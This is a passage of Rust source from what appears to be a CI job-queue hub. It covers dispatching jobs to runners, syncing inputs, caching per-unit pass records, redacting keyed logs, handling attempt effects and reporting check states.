                            "text": format!("job {job} on {runner}: {text}"),
                        }),
                    );
                }
            }),
            "thread",
        );
    }

    /// Starts admitted attempt R on RUNNER ([`Queue::start_frame`]). A keyed job's log is redacted from its first byte.
    fn start(&self, st: &St, runner: &str, r: &JobRef) {
        let j = st.job(&r.job);
        if j.as_ref().is_some_and(|j| !j.place.keys.is_empty()) {
            self.new_redactor(st, r, false);
        }
        if let Some(rr) = st.runners.get(runner) {
            // a unit-keyed stage: the runner lists the units in its container first and waits for `units-plan`
            let list = j
                .as_ref()
                .and_then(|j| j.place.pack.as_ref())
                .and_then(|p| p.units.as_ref())
                .filter(|u| !u.filtered)
                .map(|u| u.list.clone());
            if let Some(argv) = list {
                rr.session.send(Frame::UnitsAsk { r: r.clone(), argv });
            }
            rr.session.send(Self::start_frame(st, runner, r));
        }
    }

    /// Runner RUNNER's listing of attempt R's units (`units`): the answer is the plan for the job's command
    /// (`units-plan`), from the pass records at the units' keys. A listing that fails, or that cannot be keyed, answers
    /// none: the job runs whole and records nothing.
    fn units_listed(
        &self,
        st: &mut St,
        runner: &str,
        r: &JobRef,
        text: &str,
        err: Option<&str>,
        now: u64,
    ) {
        if st.attempts.frame_ok(runner, r) != Some(false) {
            return;
        }
        let Some(j) = st.job(&r.job) else {
            return;
        };
        let (fresh, project, role) = (j.spec.fresh, j.spec.project.0.clone(), j.spec.role);
        let Some(pack) = j.place.pack.clone() else {
            return;
        };
        let Some(uc) = pack.units.as_ref() else {
            return;
        };
        // the keys are the runner's: its architecture is in them
        let arch = st
            .runners
            .get(runner)
            .map_or_else(String::new, |r| r.r.arch.clone());
        let keyed = uc.with_arch(&arch);
        let uc = &keyed;
        if let Some(e) = err {
            tracing::warn!(
                "runners: {}: the units could not be listed ({e}): no pass records for it",
                r.job
            );
        }
        let ans = if err.is_some() {
            super::unitcache::Answer {
                argv: None,
                skip: false,
                run: None,
            }
        } else {
            let mine = Self::mine_names(st);
            let m = |name: &str| name == LOCAL || mine.iter().any(|n| n == name);
            let records = &mut st.records;
            // one batched look at every unit's record: a hit counts only for what the job then skips
            let have = |u: &str, k: &str| {
                records.peek(
                    &super::records::Want {
                        stage: &pack.stage,
                        key: k,
                        unit: u,
                        project: &project,
                        role,
                    },
                    &m,
                )
            };
            super::unitcache::answer(uc, &pack.stage, text, fresh, now, &have)
        };
        if let Some(run) = &ans.run {
            // a hit sets `last_hit` for each unit the job skips
            let mine = Self::mine_names(st);
            let m = |name: &str| name == LOCAL || mine.iter().any(|n| n == name);
            for u in &run.cached {
                if let Some(k) = run.keys.get(u) {
                    st.records.lookup(
                        &super::records::Want {
                            stage: &pack.stage,
                            key: k,
                            unit: u,
                            project: &project,
                            role,
                        },
                        now,
                        &m,
                    );
                }
            }
            self.flush_records(st);
            self.keep_unit_list(st, &project, role, &pack.stage, &uc.tree_key, &run.units);
        }
        if let Some(run) = ans.run {
            st.unit_runs.insert(r.job.clone(), run);
        } else {
            st.unit_runs.remove(&r.job);
        }
        if let Some(rr) = st.runners.get(runner) {
            rr.session.send(Frame::UnitsPlan {
                r: r.clone(),
                argv: ans.argv,
                skip: ans.skip,
            });
        }
    }

    /// The pass records a finished unit-keyed job leaves: each unit it ran that passed (the job's result, rows by unit).
    fn record_units(
        &self,
        st: &mut St,
        job: &str,
        result: &Value,
        machine: Option<&str>,
        now: u64,
    ) {
        let Some(run) = st.unit_runs.remove(job) else {
            return;
        };
        // only a run that went to its end says what passed: a timeout, an out-of-memory kill, a crash, an eviction or
        // an infra stop left rows half written
        if !matches!(
            verdict_of(result),
            Some(forseti::Verdict::Pass | forseti::Verdict::Red)
        ) {
            return;
        }
        // a record is the user's machines' word: a row an earlier attempt got from another runner is not
        let mine = Self::mine_names(st);
        let foreign = result
            .get("rows")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .filter_map(|r| r.get("machine").and_then(Value::as_str))
            .any(|m| m != LOCAL && !mine.iter().any(|n| n == m));
        if foreign {
            return;
        }
        let Some(j) = st.job(job) else {
            return;
        };
        let Some(pack) = j.place.pack.as_ref() else {
            return;
        };
        let ok_exits = pack
            .units
            .as_ref()
            .map(|u| u.ok_exits.clone())
            .unwrap_or_default();
        let passed = matches!(verdict_of(result), Some(forseti::Verdict::Pass));
        let rows = super::unitcache::rows_of(result);
        let (stage, project, role, tree) = (
            pack.stage.clone(),
            j.spec.project.0.clone(),
            j.spec.role,
            pack.units
                .as_ref()
                .map(|u| u.tree_key.clone())
                .unwrap_or_default(),
        );
        let machine = machine.unwrap_or(LOCAL).to_string();
        for (unit, key, tests) in super::unitcache::recordable(&run, &rows, passed, &ok_exits) {
            self.record_in(
                st,
                super::records::Record {
                    stage: stage.clone(),
                    key,
                    unit,
                    project: project.clone(),
                    role,
                    machine: machine.clone(),
                    commit: tree.clone(),
                    dirty: false,
                    tag: None,
                    tests,
                    at: now,
                    last_hit: now,
                },
            );
        }
        self.flush_records(st);
    }

    fn record_in(&self, st: &mut St, rec: super::records::Record) -> bool {
        let mine = Self::mine_names(st);
        let m = |name: &str| name == LOCAL || mine.iter().any(|n| n == name);
        st.records.put(rec, &m)
    }

    /// The `start` of attempt R on RUNNER: the job's image (a health check's canary's: the runner's own), the hosts its
    /// network grant reaches (its proxy there allows those), and the row parser of its suite.
    fn start_frame(st: &St, runner: &str, r: &JobRef) -> Frame {
        let j = st.job(&r.job);
        let image = if is_canary(&r.job) {
            st.runners.get(runner).and_then(|rr| rr.r.image.clone())
        } else {
            j.as_ref().and_then(|j| j.place.image.clone())
        };
        // a test job's rows come back as `row` frames when its suite names their parser
        let parser = j
            .as_ref()
            .and_then(|j| j.place.suite.as_ref())
            .map_or_else(|| "exit".to_string(), |s| s.parser.clone());
        let net_hosts = j.map(|j| j.place.net_hosts).unwrap_or_default();
        Frame::Start {
            r: r.clone(),
            image,
            env: vec![],
            net_hosts,
            // a runner's proxy connects only to public addresses and pins no name
            pins: vec![],
            parser,
        }
    }

    /// Tells RUNNER what attempt R's inputs F are, with the part of the overlay its trust may get; it answers with
    /// what it lacks (`sync-need`).
    fn sync_have(st: &mut St, runner: &str, r: &JobRef, f: &Frozen) {
        let Some(rr) = st.runners.get(runner) else {
            return;
        };
        match sync::overlay_for(f, rr.r.trust) {
            Ok(manifest) => {
                rr.session.send(Frame::SyncHave {
                    r: r.clone(),
                    repo: f.repo.clone(),
                    input_key: f.input_key.clone(),
                    commit: f.commit.clone(),
                    tree: f.tree.clone(),
                    manifest,
                });
                st.syncs.entry((r.job.clone(), r.attempt)).or_default();
            }
            Err(why) => Self::give_up(st, runner, r, why.message()),
        }
    }

    /// Attempt R's sync can't go on: RUNNER cancels the attempt (its reservation goes there), and why is logged.
    fn give_up(st: &mut St, runner: &str, r: &JobRef, why: &str) {
        tracing::warn!("runners: {}: the sync to {runner} stops: {why}", r.job);
        st.syncs.remove(&(r.job.clone(), r.attempt));
        if let Some(rr) = st.runners.get(runner) {
            rr.session.send(Frame::Cancel { r: r.clone() });
        }
    }

    /// RUNNER's answer for attempt R: it lacks the commit (an origin fetch, or a bundle), or these BLOBS of the
    /// overlay (sent, then asked again), or nothing (the attempt starts). Its mirror holds REFS.
    #[allow(clippy::too_many_arguments)]
    fn sync_need(
        &self,
        st: &mut St,
        runner: &str,
        r: &JobRef,
        blobs: &[Sha256],
        commit: bool,
        refs: &[String],
        now: u64,
    ) {
        let Some(f) = st.store.input(&r.job) else {
            return;
        };
        let Some(trust) = st.runners.get(runner).map(|rr| rr.r.trust) else {
            return;
        };
        // the project's deploy key for a runner of the user's, when the hub holds it (one it doesn't is asked for, and
        // the commit goes another way meanwhile)
        let origin_key = st
            .job(&r.job)
            .and_then(|j| j.place.origin_key)
            .filter(|_| commit && trust != RunnerTrust::Shared);
        let origin_cred = origin_key.as_ref().and_then(|n| {
            let v = self.keys.value(n);
            if v.is_none() {
                self.keys.ask(std::slice::from_ref(n));
            }
            v.map(|v| (n.clone(), v))
        });
        let key = (r.job.clone(), r.attempt);
        let s = st.syncs.entry(key.clone()).or_default();
        s.rounds += 1;
        // a bundle sent before has been taken in, or failed: its file goes, and a new one is made if still needed. One
        // taken in (the runner no longer lacks the commit) times the link: its bytes over the time to this answer
        let taken = s
            .bundle
            .take()
            .filter(|_| !commit)
            .map(|b| (b.size, now.saturating_sub(s.sent_at)));
        if let Some((bytes, secs)) = taken {
            st.learned.observe_transfer(runner, bytes, secs as f64);
        }
        let s = st.syncs.entry(key.clone()).or_default();
        if s.rounds > SYNC_ROUNDS {
            let why = format!("the runner still lacks the inputs after {SYNC_ROUNDS} rounds");
            return Self::give_up(st, runner, r, &why);
        }
        let Some(rr) = st.runners.get(runner) else {
            return;
        };
        let send = |fr: Frame| rr.session.send(fr);
        if commit {
            let missing = match trust {
                RunnerTrust::Shared => Ok(0),
                _ => sync::missing_bytes(&f.worktree, &f.commit, refs),
            };
            let key_name = origin_cred.as_ref().map(|(n, _)| n.clone());
            let done = missing.and_then(|m| match sync::plan(&f, trust, m, key_name.as_deref()) {
                SyncPlan::Origin { url, cred } => {
                    // the deploy key goes first, in a `key` frame like any key, and the fetch names it
                    let cred = match (cred, origin_cred) {
                        (Some(name), Some((_, value))) => {
                            let sent = send(Frame::Key(sleipnir::proto::Key {
                                r: r.clone(),
                                name: name.clone(),
                                value: sleipnir::proto::KeyValue::new(value),
                            }));
                            if sent
                                && let Some(row) = keys::row(
                                    runstav::methods::runners::AuditKind::Sent,
                                    r,
                                    &name,
                                    runner,
                                    now,
                                )
                            {
                                self.keys.record(row);
                            }
                            Some(name)
                        }
                        _ => None,
                    };
                    send(Frame::OriginFetch {
                        r: r.clone(),
                        repo: f.repo.clone(),
                        url,
                        commit: f.commit.clone(),
                        cred,
                    });
                    Ok(None)
                }
                // a push goes as a bundle too, until the hub pushes over the runner's master
                SyncPlan::Bundle { .. } | SyncPlan::Push => {
                    let b =
                        sync::make_bundle(&f.worktree, &f.commit, refs, &f.blobs.join("bundles"))?;
                    let id = format!("{}.{}", r.job, r.attempt);
                    sync::send_bundle(&send, r, &id, &b, 0)?;
                    Ok(Some(b))
                }
                SyncPlan::Never(why) => Err(villa::Error::refused(why)),
            });
            match done {
                Ok(b) => {
                    if let Some(s) = st.syncs.get_mut(&key) {
                        s.bundle = b;
                        s.sent_at = now;
                    }
                }
                Err(why) => Self::give_up(st, runner, r, why.message()),
            }
            return;
        }
        // only the blobs of this attempt's own overlay, in chunks
        let ours: Vec<[u8; 32]> = sync::overlay_for(&f, trust)
            .unwrap_or_default()
            .iter()
            .filter_map(|e| match e {
                ManifestEntry::File {
                    sha256: Sha256(s), ..
                } => Some(*s),
                ManifestEntry::Deleted { .. } => None,
            })
            .collect();
        let mut failed = None;
        for Sha256(sha) in blobs {
            if !ours.contains(sha) {
                tracing::warn!(
                    "runners: {runner} asked {} for a blob not in its overlay",
                    r.job
                );
                continue;
            }
            if let Err(e) = sync::send_blob(&send, r, &f, sha) {
                failed = Some(e);
                break;
            }
        }
        if let Some(why) = failed {
            return Self::give_up(st, runner, r, why.message());
        }
        if !blobs.is_empty() {
            return Self::sync_have(st, runner, r, &f);
        }
        st.syncs.remove(&key);
        // the runner holds these inputs now: a later job of them sends it nothing
        if let Some(rr) = st.runners.get_mut(runner)
            && !rr.synced.contains(&f.input_key)
        {
            rr.synced.push(f.input_key.clone());
            if rr.synced.len() > SYNCED_KEPT {
                rr.synced.remove(0);
            }
        }
        self.start(st, runner, r);
    }

    /// Job ID's attempt on a runner ended as RAN says (its rows merged into the result): the store's end (a job the user
    /// stopped ends cancelled, whatever its runner said), and the job layer is told with that result, the runner named.
    fn ended_there(&self, st: &mut St, id: &str, ran: Ran, now: u64, out: &mut Vec<Outcome>) {
        let fx = st.apply(id, jb::Event::Verdict(ran.verdict), now);
        // a job that ended before (its stop wait ran out) was told then
        let ended = fx
            .iter()
            .any(|(j, e)| j == id && matches!(e, jb::Effect::Ended(_)));
        self.carry(st, fx, Some(id), now, out);
        if !ended {
            return;
        }
        let mut result = ran.result;
        if let Some(e) = st.store.get(id).and_then(|j| j.phase.ended().cloned())
            && let Some(o) = result.as_object_mut()
        {
            o.insert("verdict".into(), json!(e.verdict));
        }
        out.push(Outcome::Done {
            id: id.to_string(),
            attempt: ran.attempt,
            result,
            shared: ran.shared,
            machine: ran.machine,
            back: ran.back,
        });
    }

    /// What the attempt protocol's state of job ID's current attempt means for the job's phase, carried to the store:
    /// a runner's `started` is the job's start there, its link lost a detach (for its grace), its `hello` listing it
    /// again a reattach. Verdicts, requeues and losses come as the protocol's effects ([`Queue::apply`]).
    fn sync_phase(&self, st: &mut St, id: &str, now: u64, out: &mut Vec<Outcome>) {
        if is_canary(id) {
            return;
        }
        let Some(j) = st.job(id) else { return };
        let Some((n, a)) = st.attempts.current(id) else {
            return;
        };
        if n != j.attempt {
            return;
        }
        let ev = match (&j.phase, a.state) {
            (Phase::Offered { .. }, attempts::AttemptState::Running) => jb::Event::Accepted,
            (
                Phase::Offered { .. } | Phase::Running { .. },
                attempts::AttemptState::Detached { grace_until, .. },
            ) => jb::Event::LinkLost {
                grace_until: Some(grace_until),
            },
            (Phase::Detached { .. }, attempts::AttemptState::Running) => jb::Event::Reattached,
            _ => return,
        };
        let fx = st.apply(id, ev, now);
        self.carry(st, fx, None, now, out);
    }

    /// [`Queue::sync_phase`] for every job on RUNNER.
    fn sync_runner(&self, st: &mut St, runner: &str, now: u64, out: &mut Vec<Outcome>) {
        let on: Vec<String> = st
            .store
            .live()
            .into_iter()
            .filter(|j| j.phase.runner() == Some(runner))
            .map(|j| j.id)
            .collect();
        for id in on {
            self.sync_phase(st, &id, now, out);
        }
    }

    /// Carries out the attempt state machine's EFFECTS: a verdict, a requeue or a loss is its job's event in the store,
    /// what the job layer hears into OUT.
    fn apply(&self, st: &mut St, effects: Vec<Effect>, now: u64, out: &mut Vec<Outcome>) {
        for e in effects {
            let mut was_on = None;
            // an attempt that ended, or went back to the queue, syncs no more (its bundle file goes), and holds nothing
            // on its runner as backfill counts it
            if let Effect::Verdict { job, .. }
            | Effect::Requeue { job, .. }
            | Effect::Lost { job } = &e
            {
                was_on = st.on.remove(job);
                st.syncs.retain(|(j, _), _| j != job);
                // and is sent no more keys; what its redactor held back goes with it (it could begin a key)
                st.keyed.retain(|(j, _), _| j != job);
                self.redactors().retain(|(j, _), _| j != job);
            }
            match e {
                Effect::Verdict {
                    job,
                    attempt,
                    result,
                } => {
                    let runner = st.attempts.attempt(&job, attempt).map(|a| a.runner.clone());
                    let shared = runner.clone().filter(|r| {
                        st.runners
                            .get(r)
                            .is_some_and(|x| x.r.trust == RunnerTrust::Shared)
                    });
                    let verdict = verdict_of(&result)
                        .unwrap_or_else(|| forseti::Verdict::Infra("no verdict".into()));
                    if is_canary(&job) {
                        Self::canary_ended(st, &job, Some(verdict));
                        continue;
                    }
                    if let Some(r) = &runner {
                        Self::strike_of(st, r, &verdict, now);
                    }
                    // the result counts every attempt's rows, a row's latest attempt winning, and says how they split
                    let mut result = result;
                    if let Some(j) = st.job(&job) {
                        let (spec, suite) = (j.spec, j.place.suite);
                        let rows = st.rows.remove(&job).unwrap_or_default();
                        // a run of only some rows says nothing of the whole job's time; a warm start's says so
                        if let Some(r) = &runner
                            && !rows.before(attempt)
                        {
                            let mut ran = result.clone();
                            if let Some(o) = ran.as_object_mut() {
                                o.insert(
                                    "warm".into(),
                                    was_on.as_ref().is_some_and(|w| w.warm).into(),
                                );
                            }
                            self.record_run(st, &spec, r, &ran, now);
                        }
                        result = merged(&result, &rows, &spec, suite.as_ref());
                        // the units it ran that passed are recorded
                        self.record_units(st, &job, &result, runner.as_deref(), now);
                    }
                    st.unit_runs.remove(&job);
                    let back = self.back_of(st, &job, attempt, runner.as_deref());
                    let ran = Ran {
                        attempt,
                        verdict,
                        result,
                        shared,
                        machine: runner,
                        back,
                    };
                    self.ended_there(st, &job, ran, now, out);
                }
                Effect::Requeue { job, reason } => {
                    let Some(j) = st.job(&job) else {
                        continue;
                    };
                    // the next attempt's log starts afresh; this one's is kept as its own
                    let (dir, n) = (self.exec_root.join(&job), j.attempt);
                    let kept = dir.join(format!("log.{n}"));
                    crate::soft::done(
                        crate::fsio::rename(dir.join("log"), &kept),
                        "crate::fsio::rename",
                    );
                    // the rows its log shows have their results, so the next attempt runs only the rest; this one
                    // stops once its runner is heard from again
                    if let Some(suite) = &j.place.suite {
                        self.rows_from_log(st, &job, n, &suite.parser, &kept);
                        if selects_rows(&j.spec, Some(suite)) {
                            st.cancel_late.insert((job.clone(), n));
                            // every listed row has its result already: the job ends from them, judged as a finish
                            // is, and nothing runs again
                            let done = st.rows.get(&job).map(Rows::done).unwrap_or_default();
                            if forseti::split::remaining_rows(&suite.listed, &done).is_empty() {
                                let rows = st.rows.remove(&job).unwrap_or_default();
                                let ran = json!({"verdict": "Pass"});
                                let result = merged(&ran, &rows, &j.spec, Some(suite));
                                let runner = st.attempts.attempt(&job, n).map(|a| a.runner.clone());
                                let shared = runner.clone().filter(|r| {
                                    st.runners
                                        .get(r)
                                        .is_some_and(|x| x.r.trust == RunnerTrust::Shared)
                                });
                                let ran = Ran {
                                    attempt: n,
                                    verdict: verdict_of(&result).unwrap_or(forseti::Verdict::Pass),
                                    result,
                                    shared,
                                    machine: runner,
                                    back: None,
                                };
                                self.ended_there(st, &job, ran, now, out);
                                continue;
                            }
                        }
                    }
                    let fx = st.apply(&job, jb::Event::Requeued(requeue_of(&reason)), now);
                    self.carry(st, fx, None, now, out);
                }
                Effect::Lost { job } if is_canary(&job) => {
                    let lost =
                        forseti::Verdict::Infra(forseti::classify::infra::RUNNER_LOST.into());
                    Self::canary_ended(st, &job, Some(lost));
                }
                Effect::Lost { job } => {
                    let ev = match st.job(&job).map(|j| j.phase) {
                        Some(Phase::Detached { .. }) => jb::Event::GraceEnded,
                        _ => jb::Event::LinkLost { grace_until: None },
                    };
                    let fx = st.apply(&job, ev, now);
                    self.carry(st, fx, Some(&job), now, out);
                    match st.store.get(&job).map(|j| j.phase) {
                        Some(Phase::Ended(End {
                            how: How::Lost(_), ..
                        })) => out.push(Outcome::Lost { id: job }),
                        Some(Phase::Ended(e)) => out.push(Outcome::Done {
                            id: job,
                            attempt: 0,
                            result: json!({ "verdict": e.verdict }),
                            shared: None,
                            machine: None,
                            back: None,
                        }),
                        _ => {}
                    }
                }
                Effect::Ignore { notice } => tracing::info!("runners: {notice}"),
                Effect::ResumeLog {
                    job,
                    attempt,
                    offset,
                } => {
                    let Some(a) = st.attempts.attempt(&job, attempt) else {
                        continue;
                    };
                    let r = JobRef {
                        job: job.clone(),
                        attempt,
                        nonce: a.nonce,
                    };
                    let runner = a.runner.clone();
                    // a keyed job's log is taken in again only through a redactor of all its keys, from where the
                    // hub's copy ends; with a key not back yet it waits for `runners/keys`
                    let keys = st.job(&job).map(|j| j.place.keys).unwrap_or_default();
                    let copied = self
                        .redactors()
                        .get(&(job.clone(), attempt))
                        .map(|rd| rd.consumed);
                    let offset = if keys.is_empty() {
                        offset
                    } else if let Some(c) = copied {
                        c
                    } else if self.keys.missing(&keys).is_empty() {
                        self.new_redactor(st, &r, true)
                    } else {
                        // its log and result wait for the keys (a hub restart): the user is asked for them, a card
                        // that is never answered from the event
                        self.keys.ask(&self.keys.missing(&keys));
                        continue;
                    };
                    // a late attempt whose rows the next attempt reruns is stopped, its log and result kept: no row
                    // runs to its end twice
                    let stop = st.cancel_late.remove(&(job.clone(), attempt));
                    if let Some(rr) = st.runners.get(&runner) {
                        rr.session.send(Frame::Attach {
                            r: r.clone(),
                            log_offset: offset,
                        });
                        if stop {
                            rr.session.send(Frame::Cancel { r });
                        }
                    }
                }
                Effect::KeepLate { .. } => {}
                Effect::SendCancel { runner, r } => {
                    if let Some(rr) = st.runners.get(&runner) {
                        rr.session.send(Frame::Cancel { r });
                    }
                }
            }
        }
    }
}

/// How an attempt on a runner ended: its number, verdict and result, the runner when it is a `shared` one, the runner
/// it ran on, and what it returned to put back.
struct Ran {
    attempt: u32,
    verdict: forseti::Verdict,
    result: Value,
    shared: Option<String>,
    machine: Option<String>,
    back: Option<returned::Back>,
}

/// A job's room on this machine: dropping it gives the room back ([`Queue::release`]).
pub struct Slot {
    q: Arc<Queue>,
    id: String,
}

impl Drop for Slot {
    fn drop(&mut self) {
        self.q.release(&self.id);
    }
}

/// Where a placement put a job: here with its grant, or on a runner, each with the time it is expected to take there
/// (and on a runner whether the start is warm); or not yet, and why.
/// Why JOB (placed as PLACE says) went to CHOSEN and not elsewhere, in words: "pinned by you" (or "pinned by its
/// starter") when its machine was named. Otherwise CHOSEN's estimate first, then each other machine of CANDS: why it
/// was passed over (DROPPED: held for the head or refused by admission; else its filter's refusal), or its estimate
/// ("r1: about 4 min, warm cache; local: every job slot of the machine is in use").
#[allow(clippy::too_many_arguments)]
fn why_placed(
    job: &Job,
    place: &Placement,
    cands: &[Candidate],
    ctx: &PlaceCtx,
    learned: &Learned,
    warmth: &dyn Fn(&Candidate) -> Option<Warmth>,
    chosen: &str,
    dropped: &[(String, String)],
) -> String {
    if place.machine != Machine::Auto {
        return if place.by_user {
            "pinned by you"
        } else {
            "pinned by its starter"
        }
        .into();
    }
    let estimate = |c: &Candidate| {
        let w = warmth(c);
        let total = forseti::finish_with(job, c, ctx.now, learned, w).total_s;
        let warm = if w.is_some_and(Warmth::warm) {
            ", warm cache"
        } else {
            ""
        };
        format!("about {:.0} min{warm}", (total / 60.0).ceil().max(1.0))
    };
    let mut parts: Vec<String> = cands
        .iter()
        .filter(|c| c.name == chosen)
        .map(|c| format!("{chosen}: {}", estimate(c)))
        .collect();
    for c in cands.iter().filter(|c| c.name != chosen) {
        let why = dropped
            .iter()
            .find(|(n, _)| *n == c.name)
            .map(|(_, w)| w.clone())
            .or_else(|| {
                forseti::place::filter(job, c, ctx.send, ctx.machines_cell_allows)
                    .err()
                    .map(|r| wait_text(&r))
            })
            .unwrap_or_else(|| estimate(c));
        parts.push(format!("{}: {why}", c.name));
    }
    parts.join("; ")
}

enum Placed {
    Here(forseti::Grant, f64),
    There(String, f64, bool),
    Wait(WaitReason),
}

/// The features a Linux runner offers a job of PROJECT: what its probe found, except `kvm` and `udmabuf`, plus the
/// opt-ins ENABLED for `(feature, PROJECT)` (D2): `sandbox` always, `udmabuf` and `render` when the probe found the
/// device or a GPU, only on a `mine` runner. `kvm` on a `mine` runner stays a probe fact for every project; on a
/// `my-cloud` or `shared` one it needs the hub's opt-in for PROJECT **and** the runner's own, which its probe lists as
/// `kvm-for:PROJECT` (its `runner.conf`).
fn advertised(
    probed: &[String],
    enabled: &BTreeSet<(Feature, ProjectId)>,
    project: &ProjectId,
    trust: RunnerTrust,
) -> Vec<String> {
    let has = |d: &str| probed.iter().any(|x| x == d);
    let mut f: Vec<String> = probed
        .iter()
        .filter(|p| !matches!(p.as_str(), "kvm" | "udmabuf") && !p.starts_with("kvm-for:"))
        .cloned()
        .collect();
    let on = |feature: Feature| enabled.contains(&(feature, project.clone()));
    if has("kvm")
        && (trust == RunnerTrust::Mine || (on(Feature::Kvm) && has(&format!("kvm-for:{project}"))))
    {
        f.push("kvm".into());
    }
    if trust == RunnerTrust::Mine {
        for (feature, device) in [
            (Feature::Sandbox, None),
            (Feature::Udmabuf, Some("udmabuf")),
            (Feature::Render, Some("gpu")),
            (Feature::Ptrace, None),
        ] {
            if on(feature) && device.is_none_or(has) {
                f.push(feature.name().into());
            }
        }
    }
    f
}

/// What a job needs to start, as admission checks it (its minimum memory; its minimum cores, the hub knowing no CPU
/// history).
fn need_of(job: &Job) -> forseti::Need {
    let unknown = Expected {
        minutes: forseti::history::DEFAULT_MINUTES,
        cpu: f64::from(job.spec.cores.min),
        mem_p95_mib: None,
        io_p95_mbps: None,
    };
    forseti::Need::of(job, &unknown)
}

/// Whether NEED fits budget B.
fn fits(need: &forseti::Need, b: &forseti::Budget) -> bool {
    b.mem_mib >= need.mem_mib as i64 && b.cpu >= need.cpu
}

/// The bytes of the artifacts JOB uses that are present on a runner other than ON: what ON lacks for them.
fn artifact_gap(st: &St, job: &Job, on: &str) -> u64 {
    job.spec
        .artifacts
        .iter()
        .filter_map(|a| st.artifacts.present_on(&a.key))
        .filter(|(runner, _)| runner != on)
        .map(|(_, size)| size)
        .sum()
}

/// The bytes of F's overlay and extras: what a runner that never synced these inputs lacks at least.
fn overlay_bytes(f: &Frozen) -> u64 {
    f.manifest
        .iter()
        .chain(&f.extras)
        .map(|e| match e {
            ManifestEntry::File { size, .. } => *size,
            ManifestEntry::Deleted { .. } => 0,
        })
        .sum()
}

/// Runner NAME as backfill reads it at NOW: what the hub runs there; its budget comes from its `ready`.
fn runner_state(name: &str, now: u64, running: Vec<RunningJob>) -> forseti::MachineState {
    forseti::MachineState {
        name: name.into(),
        profile: forseti::Profile::Dedicated,
        now,
        boot_id: String::new(),
        mem_total_mib: 0,
        mem_available_mib: 0,
        psi: forseti::Psi::default(),
        disk_free_gb: 0,
        disk_total_gb: 0,
        disk_unused_gib: 0,
        disk_health: Default::default(),
        on_ac: true,
        last_start: None,
        last_start_small: false,
        running,
        features: vec![],
        reachable: true,
        others: vec![],
        island: None,
    }
}

impl OnMachine {
    /// The job ID as a running job of its machine: it holds what it was granted, all in use (the hub can't see its
    /// memory), and gives it back at its expected end.
    fn running(&self, id: &str) -> RunningJob {
        RunningJob {
            id: JobId(id.into()),
            priority: self.priority,
            started: self.since,
            reserve_mib: self.reserve_mib,
            current_mib: self.reserve_mib,
            cores: self.cores,
            expected: Expected {
                minutes: self.expected_s / 60.0,
                cpu: f64::from(self.cores),
                mem_p95_mib: None,
                io_p95_mbps: None,
            },
            restartable: self.restartable,
            evicted_once: false,
            long_build: false,
        }
    }
}

/// The jobs EFFECTS are about.
fn jobs_of(effects: &[Effect]) -> Vec<String> {
    effects
        .iter()
        .filter_map(|e| match e {
            Effect::Verdict { job, .. }
            | Effect::Requeue { job, .. }
            | Effect::Lost { job }
            | Effect::ResumeLog { job, .. }
            | Effect::KeepLate { job, .. } => Some(job.clone()),
            Effect::SendCancel { r, .. } => Some(r.job.clone()),
            Effect::Ignore { .. } => None,
        })
        .collect()
}

/// What a queued job's PHASE waits for, in words (a held one's need or path, a ready one's reason).
fn waits(phase: &Phase) -> String {
    match phase {
        Phase::Ready { why, .. } => jb::render::why(why),
        p => jb::render::phase(p),
    }
}

/// A running job of the local runner's.
fn running(id: &str, eff: Priority, now: u64, reserve_mib: u64, cores: u32) -> RunningJob {
    RunningJob {
        id: JobId(id.into()),
        priority: eff,
        started: now,
        reserve_mib,
        current_mib: 0,
        cores,
        expected: Expected {
            minutes: forseti::history::DEFAULT_MINUTES,
            cpu: f64::from(cores),
            mem_p95_mib: None,
            io_p95_mbps: None,
        },
        restartable: true,
        evicted_once: false,
        long_build: false,
    }
}

/// How many finished checks the queue keeps to answer `jobs/check-state` after the end.
const CHECKS_KEPT: usize = 256;

/// Who may hold a pin of the user's (`jobs pin`).
const USER_PIN: &str = "user";

/// The checks and `jobs` views of the queue (docs/develop/hub.md, "Runners: checks").
impl Queue {
    /// Calls CB with every check that ends, once, when its last stage's row is final.
    pub fn on_check_ended(&self, cb: CheckEndedCb) {
        saman::lock(&self.check_cb).push(cb);
    }

    /// The checks that ended since the last call, told to their callbacks and returned. A stage's log is the job's own.
    pub fn take_check_ends(&self) -> Vec<runstav::methods::runners::CheckEnded> {
        let mut ends = {
            let mut st = self.lock();
            let ends = std::mem::take(&mut st.check_ends);
            for e in &ends {
                st.finished_checks.insert(e.check.clone(), e.clone());
            }
            while st.finished_checks.len() > CHECKS_KEPT {
                let Some(k) = st.finished_checks.keys().next().cloned() else {
                    break;
                };
                st.finished_checks.remove(&k);
            }
            ends
        };
        for e in &mut ends {
            for s in &mut e.stages {
                if s.log.is_none() {
                    let log = self.exec_root.join(&s.job).join("log");
                    if log.exists() {
                        s.log = Some(log.display().to_string());
                    }
                }
            }
        }
        if !ends.is_empty() {
            let cbs = saman::lock(&self.check_cb);
            for e in &ends {
                for cb in cbs.iter() {
                    cb(e);
                }
            }
        }
        ends
    }

    /// The job in flight with IDENTITY under ROLE: a job with that identity joins it.
    pub fn find_live(&self, identity: &str, role: forseti::Role) -> Option<super::checks::LiveJob> {
        self.lock().checks.join(identity, role)
    }

    /// The author's pass of IDENTITY to reuse, judged under WANT.
    pub fn reusable(
        &self,
        identity: &str,
        want: &forseti::cachekey::Want,
        now: u64,
    ) -> Option<forseti::cachekey::Cached> {
        self.lock().checks.reuse(identity, want, now)
    }

    /// A check under way. ENDS are the stages that already ended (a reused pass): a check with none left ends at once.
    pub fn open_check(
        &self,
        rec: super::checks::CheckRec,
        mut ends: BTreeMap<String, super::checks::JobEnd>,
    ) {
        let mut st = self.lock();
        // a stage's job that ended before the check was opened (a fast one) is told as it ended
        let now = crate::clock::wall_secs() as u64;
        for s in &rec.stages {
            if ends.contains_key(&s.job) {
                continue;
            }
            if let Some(e) = st.store.get(&s.job).and_then(|j| j.phase.ended().cloned()) {
                ends.insert(
                    s.job.clone(),
                    super::checks::JobEnd {
                        verdict: e.verdict,
                        tests: None,
                        machine: String::new(),
                        started: now,
                        ended: now,
                        log: None,
                    },
                );
            }
        }
        if let Some(done) = st.checks.open_with(rec, ends) {
            st.check_ends.push(done);
        }
    }

    /// `jobs/check-state`: where CHECK stands.
    pub fn check_state(&self, check: &str) -> Option<runstav::methods::runners::CheckState> {
        use runstav::methods::runners::{CheckState, StageState, Verdict};
        let st = self.lock();
        let state_of = |v: Verdict, why: Option<&forseti::Verdict>| match (v, why) {
            (Verdict::Pass, _) => "pass".to_string(),
            (Verdict::Fail, _) => "fail".to_string(),
            (Verdict::Stopped, _) => "stopped".to_string(),
            (Verdict::Infra, Some(w)) => format!("infra: {w}"),
